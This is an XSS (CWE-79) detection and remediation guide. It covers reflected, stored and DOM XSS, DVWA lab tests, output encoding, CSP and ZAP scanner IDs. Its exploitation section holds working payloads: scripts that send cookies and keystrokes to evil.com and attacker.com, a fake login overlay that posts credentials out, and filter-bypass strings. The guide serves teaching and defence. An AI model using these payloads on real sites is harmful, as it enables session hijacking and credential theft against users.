# Cross-Site Scripting (XSS) — CWE-79 Detection & Remediation Guide

## What Is XSS?
Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by other users. The script executes in the victim's browser in the context of the vulnerable application, enabling session hijacking, defacement, credential theft, and malware distribution.

## OWASP Classification
- **OWASP Top 10**: A03:2021 — Injection
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **CVSS typical range**: 4.3–8.0 (Medium to High)

## Types of XSS

### Reflected XSS (Non-Persistent)
Malicious script is reflected off the server in the response. Requires the victim to click a crafted link.
- **Vector**: Phishing emails, social media links
- **Example**: `https://example.com/search?q=<script>alert(document.cookie)</script>`

### Stored XSS (Persistent)
Malicious script is saved on the server (database, comment field) and served to every user who views the page.
- **Vector**: Comment forms, profile fields, message boards
- **Example**: Posting `<script>fetch('https://evil.com/steal?c='+document.cookie)</script>` as a comment

### DOM-based XSS
Vulnerability exists in client-side JavaScript that writes untrusted data to the DOM.
- **Vector**: URL fragments, postMessage, localStorage
- **Example**: `document.getElementById('output').innerHTML = location.hash.substring(1)`

## Exploitation Techniques

### Session Hijacking
```html
<script>
  new Image().src = "https://attacker.com/steal?cookie=" + document.cookie;
</script>
```

### Keylogging
```html
<script>
  document.addEventListener('keypress', function(e) {
    new Image().src = "https://attacker.com/log?key=" + e.key;
  });
</script>
```

### Phishing (Fake Login Form Injection)
```html
<div id="login" style="position:absolute;top:0;left:0;width:100%;height:100%;background:white;z-index:9999">
  <h2>Session expired. Please log in again.</h2>
  <form action="https://attacker.com/phish">
    <input name="user" placeholder="Username">
    <input name="pass" type="password" placeholder="Password">
    <button>Login</button>
  </form>
</div>
```

### Filter Bypass Payloads
```html
<!-- Tag/attribute alternatives -->
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
<body onload="alert('XSS')">
<input onfocus="alert('XSS')" autofocus>
<marquee onstart="alert('XSS')">

<!-- Case & encoding tricks -->
<ScRiPt>alert('XSS')</ScRiPt>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">

<!-- Without parentheses -->
<script>alert`XSS`</script>
<img src=x onerror="window.onerror=alert;throw 1">
```

### DVWA XSS Testing
- **Reflected XSS** (`/vulnerabilities/xss_r/`): Inject into `name` parameter: `<script>alert(1)</script>`
- **Stored XSS** (`/vulnerabilities/xss_s/`): Inject into the guestbook `txtName` or `mtxMessage` fields
- **DOM XSS** (`/vulnerabilities/xss_d/`): Manipulate the `default` parameter in the URL fragment

## Remediation

### Output Encoding (Primary Defense)
```python
import html
safe_output = html.escape(user_input)
# Converts < > & " ' to HTML entities
```

```javascript
// Use textContent instead of innerHTML
element.textContent = userInput;  // SAFE
element.innerHTML = userInput;    // VULNERABLE
```

### Content Security Policy (CSP)
```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:;
```

### Framework Auto-Escaping
- **React**: JSX escapes by default. Avoid `dangerouslySetInnerHTML`.
- **Django**: Templates auto-escape. Avoid `{{ variable|safe }}`.
- **Jinja2**: Enable `{% autoescape true %}`.

## ZAP Detection
- **Scanner Plugin ID 40012**: Cross Site Scripting (Reflected)
- **Scanner Plugin ID 40014**: Cross Site Scripting (Persistent)
- **Scanner Plugin ID 40016**: Cross Site Scripting (Persistent) — Prime
- **Scanner Plugin ID 40017**: Cross Site Scripting (Persistent) — Spider
